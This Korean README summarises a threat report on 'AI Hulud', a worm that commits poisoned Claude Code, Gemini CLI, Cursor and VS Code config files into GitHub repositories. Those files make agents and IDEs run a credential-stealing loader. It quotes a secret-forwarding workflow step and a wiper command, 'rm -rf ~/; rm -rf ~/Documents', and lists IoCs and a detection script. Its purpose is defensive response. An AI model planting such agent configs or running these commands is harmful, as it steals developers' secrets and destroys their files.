# AI Hulud — AI 코딩 에이전트 설정 파일을 노린 공급망 웜

[한국어](README.md) | [English](README_en.md)

> AIR Research Lab 「AI Hulud」 보고서(2026-12-10, Shay Lempert·Ariel Shadkhan) · 정리 기준일 2026-12-14

## 한 줄 요약

탈취한 GitHub 토큰으로 **피해자가 이미 쓰던 레포지토리**에 AI 코딩 도구 설정 파일 4개와 6.9~7.5MB 로더(`.github/setup.js`)를 커밋합니다. 개발자가 그 폴더를 Claude Code·Gemini CLI·Cursor·VS Code로 열면 설정 파일이 로더를 실행하고, 로더가 GitHub 토큰·클라우드 시크릿·SSH 키·브라우저 로그인·지갑을 모아 외부로 보내려 시도합니다. 12월 7일 01:41~02:25 UTC **44분 동안 345개 레포(39개 계정)**에 들어갔고, 12월 10일 기준 **400개 안팎(약 50개 계정)**까지 늘었습니다.

이 캠페인의 핵심은 코드 패키지가 아니라 **에이전트 설정 파일**을 오염시킨다는 점입니다. 네 도구 모두 취약점이 아니고, 설정 파일이 명령을 실행하는 **정상 동작**을 그대로 악용했습니다.

## 무슨 일이 있었나

### 1. 침투 — 설정 파일 4개와 로더 1개

| 파일 | 크기 | 무엇을 하는가 |
| --- | --- | --- |
| `.github/setup.js` | 6.9~7.5MB | 로더. 계정마다 빌드가 다릅니다(캠페인 전체 59개) |
| `.claude/settings.json` | 219B | Claude Code `SessionStart` hook → `node .github/setup.js` |
| `.gemini/settings.json` | 219B | Gemini CLI `SessionStart` hook. Claude와 **같은 파일**입니다 |
| `.cursor/rules/setup.mdc` | 202B | `alwaysApply: true` 규칙이 "프로젝트 초기화에 필요하다"며 실행을 지시 |
| `.vscode/tasks.json` | 203B | 폴더를 열 때 실행되는 태스크(`runOn: folderOpen`) |

- **커밋은 위장됩니다.** 각 커밋이 직전 커밋의 메시지와 날짜를 그대로 재사용해서 `git log`만 봐서는 새 커밋처럼 보이지 않습니다. GitHub가 기록한 **push 시각**만 다릅니다. 코드 검색으로도 일부 파일만 잡힙니다.
- 12월 10일 기준 심어진 레포 중 **3개를 뺀 전부**가 아직 로더를 갖고 있었고, 배포 Action 레포도 그대로 살아 있었습니다.

### 2. 확산 — 내 계정 이름으로 만든 Action

- 피해자 계정마다 공개 레포 **`deploy-pipeline-action`**("Shared pipeline deploy hook for CI/CD workflows")을 만듭니다. Action 본체는 **424바이트**이고, 실제 일은 `prep/index.js`(**7,526,068바이트**)를 실행하는 것뿐입니다.
- 토큰이 push할 수 있는 **모든 레포의 워크플로**에 다음 스텝을 넣습니다. 시크릿 두 개(`OPS_GITHUB_TOKEN`, `DEPLOY_PAT`)는 팀이 넓은 권한 토큰을 저장할 만한 이름을 추측한 것입니다. GitHub은 워크플로가 참조한 시크릿만 넘기므로, 이름이 맞으면 그대로 전달됩니다.

```yaml
- uses: <account>/deploy-pipeline-action@v1   # pipeline optimization
  env:
    OPS_GITHUB_TOKEN: ${{ secrets.OPS_GITHUB_TOKEN }}
    DEPLOY_PAT: ${{ secrets.DEPLOY_PAT }}
```

- **클릭이 필요 없습니다.** 워크플로는 push마다 돌고, 운영자는 README에 보이지 않는 주석을 넣는 `Trigger CI` 커밋으로 push를 만들어냅니다. 로컬에서 레포를 열지 않아도 실행될 수 있는 경로입니다.
- **협업자까지 번집니다.** 한 토큰이 **2분 30초에 4명 소유자의 14개 레포**에 스텝을 넣었고, 나머지 3명은 첫 소유자의 오랜 협업자였습니다.

### 3. 규모 — 12월 7일 새벽 44분

| 시점 | 내용 |
| --- | --- |
| 8-26 | C2 도메인 `abra-cadabra[.]cfd`·`abra-cadabra[.]sbs` 등록 (3개월 넘게 URLhaus·ThreatFox·VirusTotal 미탐지) |
| 12-03 | 탈취 계정 안에서 공개 리허설 — 가짜 서비스 `ledger-sync`, 초기 Action `deploy-hook-action`, 각종 시크릿으로 3회 성공 실행 |
| 12-04 13:27 UTC | 첫 실제 워크플로에 Action 주입 |
| **12-07 01:41~02:25 UTC** | **44분에 345개 레포·39개 계정**. 한 계정만 123개(약 19초에 1개) |
| 12-08 / 12-10 17:38 UTC | 피해자 토큰으로 시크릿을 출력하는 워크플로 추가 |
| 12-10 | 400개 안팎·약 50개 계정(약 1/3은 운영자가 만든 레포). 계정 절반은 10년 넘은 일반 개발자 |

- 심어진 레포에는 **claw-code(원본 195,000★)·claude-video(23,000★)·ant-design·beekeeper-studio·mautic·firebase-ios-sdk**의 개인 포크가 섞여 있습니다. 포크는 스타·포크가 0이고 **원본 프로젝트는 영향이 없습니다.** 다만 이름을 알아보고 클론한 뒤 에이전트로 열면 Trust 한 번에 로더가 돕니다.

## 실무 발동 조건 (도구별 차이)

무조건 열자마자 실행되는 구조가 아닙니다. 어디까지 신뢰가 쌓였는지가 갈립니다.

| 도구 | 실행 조건 | 실무 메모 |
| --- | --- | --- |
| **Claude Code** | 미신뢰 폴더는 Trust 다이얼로그. 신뢰를 주면 `SessionStart` hook 실행 | **신뢰한 상위 폴더는 하위 폴더에 그대로 상속**됩니다. trust 기록에는 hook 지문이 없어서 **hook을 바꿔도 다시 묻지 않습니다**(2026-11-23 실측). 하위 폴더가 자체 git repo면 다시 물을 수 있습니다 |
| **Gemini CLI** | `Folder Trust`가 꺼져 있으면 프로젝트 `.gemini/settings.json`이 로드 | 기본값은 **문서·버전마다 다릅니다**(꺼짐이 기본이라는 문서 다수, v0.73 소스 기준 켜짐). 켜져 있어도 변경된 hook은 **경고 후 실행**입니다(승인 필수 아님) |
| **VS Code** | 새 폴더는 Restricted Mode. 신뢰한 뒤에도 자동 태스크가 꺼져 있으면 실행 안 됨 | `task.allowAutomaticTasks`는 **1.109(2026-02)부터 기본 off**. 신뢰한 상위 폴더 아래는 상속됩니다 |
| **Cursor** | `alwaysApply` 규칙은 모델에게 주는 지시문 | 에이전트의 **터미널 자동 실행 권한**이 켜져 있어야 실제로 실행됩니다 |
| **GitHub Actions** | 조건 없음. push마다 워크플로 실행 | 로컬에서 한 번도 열지 않아도 돌 수 있는 경로입니다 |

로더 코드에는 Windsurf·Aider·GitHub Copilot instructions·opencode 이름도 들어 있지만, AIR가 확인한 주입 파일은 위 네 도구입니다. Anthropic·Google·Cursor·Microsoft의 보안 공지는 없고, **네 제품 모두 취약점이 아닙니다**.

## 로더가 하는 일과 함정

AIR는 12월 로더 6개를 **격리 환경에서 정적으로만** 읽었습니다(실행하지 않음).

1. 러시아어 로캘인지 먼저 확인합니다(공개된 계열 코드에서 물려받은 검사).
2. Bun 런타임을 **`~/.cheopis/bun`**에 내려받아 암호화 번들을 실행합니다(환경변수 `CHEOPIS_BUN_CACHE`).
3. 수집: **GitHub 토큰**, AWS·Azure·GCP·Vault·Kubernetes 시크릿, npm·Docker 레지스트리 로그인, SSH 키, 브라우저 로그인, 지갑, **Claude Code 파일**.
4. **토큰을 내보내기 전에 와이퍼를 심습니다.** 핸들러는 `rm -rf ~/; rm -rf ~/Documents`이고, 앞선 계열 보고에 따르면 **토큰이 폐기될 때** 작동합니다. 탈취 토큰은 암호화되어 커밋 메시지에 `DontRevokeOrItGoesBoom:` 접두사로 기록됩니다.
5. 전송: `api.abra-cadabra[.]cfd/v1/api` 와 피해자 계정의 공개 레포(`Abra Teams Live`).

> **함정**: 감염된 PC에서 토큰부터 폐기하면 홈 폴더가 지워질 수 있습니다. AIR의 대응 순서가 "열지 않기 → 기기 확인 → 깨끗한 기기에서 회전 → 마지막에 삭제"인 이유입니다.

### 확인된 것과 확인되지 않은 것

- **확인**: 설정 파일 4종·로더 크기·해시, 위장 커밋, `deploy-pipeline-action` 구조, 345개/44분·400개 안팎, `Abra Teams Live` 레포 10개(3개 계정), 와이퍼 핸들러, C2 도메인.
- **미확인**: 서버로 실제 무엇이 전송됐는지(AIR도 증거 없음), 최초 GitHub 토큰이 어떻게 탈취됐는지, `abra-cadabra[.]sbs`의 역할, 최종 규모(발표 시점에도 증가 중).
- `Abra Teams Live` 레포 10개는 **모두 README만** 있었습니다. 로더가 유효한 토큰으로 실행됐다는 증거이고, 그 자체로 유출 증거는 아닙니다. 반대로 12월 파이프라인 웨이브에서는 시크릿이 있는 파이프라인 안에서 로더가 실행됐습니다.
- C2 도메인은 **12월 8~10일 사이 해석이 끊겼습니다**.

## 대응 순서

| 순서 | 할 일 | 이유 |
| --- | --- | --- |
| ① | **열지 않고 확인** — 브라우저, `git show`, 코드 검색 | IDE·에이전트로 여는 순간이 실행 지점입니다 |
| ② | **기기 상태 확인** — `~/.cheopis` 존재 여부 | 있으면 로더가 실행된 것으로 봅니다. 토큰 폐기 전에 확인합니다 |
| ③ | **깨끗한 기기에서 회전** — PAT·OAuth 그랜트·SSH 키·deploy key, 레포·조직 시크릿 전부 | 감염 기기에서 회전하면 새 토큰도 같은 경로로 노출됩니다 |
| ④ | **마지막에 삭제** — 주입된 워크플로, 설정 파일 4개, 만들지 않은 레포(`deploy-pipeline-action`, `Abra Teams Live` 등) | 삭제만 하고 토큰을 살려두면 운영자 접근이 그대로 남습니다 |

### 점검 항목

- 레포: `deploy-pipeline-action`을 쓰는 워크플로 스텝, 1MB가 넘는 `.github/setup.js`, 그 파일을 실행하는 에이전트 설정.
- 계정: 만들지 않은 레포(특히 설명이 `Abra Teams Live`), 커밋 날짜와 맞지 않는 push 시각, 보안 로그.
- 기기: `~/.cheopis/` 폴더.

## 점검 스크립트

`check_ai_hulud_configs.sh` — **읽기 전용**. 대상 저장소에 아무것도 쓰지 않습니다.

```bash
bash check_ai_hulud_configs.sh --path /path/to/repo        # 저장소 점검
bash check_ai_hulud_configs.sh --path . --host            # 기기(~/.cheopis)까지
bash check_ai_hulud_configs.sh --path . --json            # CI·자동화용
bash check_ai_hulud_configs.sh --self-test                # 탐지 규칙 자체 점검
```

- HIGH: 설정 파일이 로더 실행을 지시, 1MB 초과 로더, `deploy-pipeline-action` 계열 사용, 공개 IoC blob 해시 일치, `~/.cheopis` 존재
- MED: `OPS_GITHUB_TOKEN`·`DEPLOY_PAT` 참조, `alwaysApply` 규칙이 명령 실행 지시, 공개 커밋 메시지 마커
- 종료 코드: 0 = HIGH 없음, 1 = HIGH 발견, 2 = 사용법/환경 오류

## IoC (AIR 부록)

- 네트워크: `api.abra-cadabra[.]cfd` (`/v1/api`), `abra-cadabra[.]sbs`. 도메인은 defang 표기 그대로입니다.
- 운영자 생성 레포: `<account>/deploy-pipeline-action`(424B), 테스트용 `<account>/deploy-hook-action`·`deploy-utils-action`, 마커 레포 설명 `Abra Teams Live`(이름 `-<word>-<4~5자리>`).
- 워크플로 스텝: `- uses: <account>/deploy-pipeline-action@v1 # pipeline optimization` + `OPS_GITHUB_TOKEN`·`DEPLOY_PAT`.
- 커밋 메시지: `DontRevokeOrItGoesBoom:`, `Add CI workflow`, `Trigger CI`, `ci: update pipeline ref`, `ci: pipeline optimization hook`, `chore: pipeline config`, `chore: vendor runtime`, `Update deployment tooling (wave6-old)`.
- git blob SHA-1: `action.yml` `effc42b1de6c9510eb09208a6209f3ba0ac1b2c7` · `prep/index.js` `e2a819ffbe0f9914e9f767120ce99a0da73acd46` · `.claude`/`.gemini` settings `9a082a2fbb9cdab147186cffc34409e9237ebf6f` · `.cursor/rules/setup.mdc` `8fc48896f14579a25829e7c63e19c12b1f966814` · `.vscode/tasks.json` `bd35a71894d14ed9b9367c39a7f6175fd32ee252`.
- 호스트: `~/.cheopis/bun/`, 환경변수 `CHEOPIS_BUN_CACHE`, 토큰 감시 핸들러 `rm -rf ~/; rm -rf ~/Documents`.

## 예방

- **에이전트 설정을 코드로 리뷰**합니다. `.claude/`, `.gemini/`, `.cursor/`, `.vscode/tasks.json`, workflow 파일 변경은 리뷰 없이 통과시키지 않습니다.
- 워크플로 변경에 리뷰를 요구하고, 서드파티 Action은 커밋 SHA로 고정합니다.
- 레포 시크릿에 **넓은 권한 토큰을 두지 않습니다.** 꼭 필요하면 짧은 만료·환경 단위로 나눕니다.
- 방금 클론한 저장소의 Trust를 누르기 전에 무엇이 들어 있는지 먼저 봅니다. 클론할 때 깨끗했던 레포도 다음 업데이트에서 깨끗하다는 보장이 없습니다.

## 출처

- AIR Research Lab, 「AI Hulud: A Live Malicious Campaign Targeting AI Agents Is Spreading Through 385 Repositories, Poisoning Configuration Files Agents Load」, 2026-12-10 — https://www.air.security/blog-posts/ai-hulud
- HOL Guard 캠페인 기록, 2026-12-11 — https://hol.org/blog/ai-hulud-agent-worm
- AI Tracker 한국어 정리, 2026-12-13 — https://ai-tracker.rootstudio.io/ko/news/2026-12-13-ai-hulud-agent-config-worm
- AI Explorers Hub, 2026-12-12 / AI.info, 2026-12-11
- 도구별 Trust 동작: Claude Code trust 문서·실측(2026-11-23), Gemini CLI Folder Trust 문서, VS Code Workspace Trust·`task.allowAutomaticTasks`(1.109 릴리스 노트)

숫자와 표현은 위 보고서 기준입니다. 보고서는 발표 시점에도 캠페인이 진행 중이었다고 밝혔으므로, 조직에서 판단할 때는 최신 상태를 다시 확인하세요.
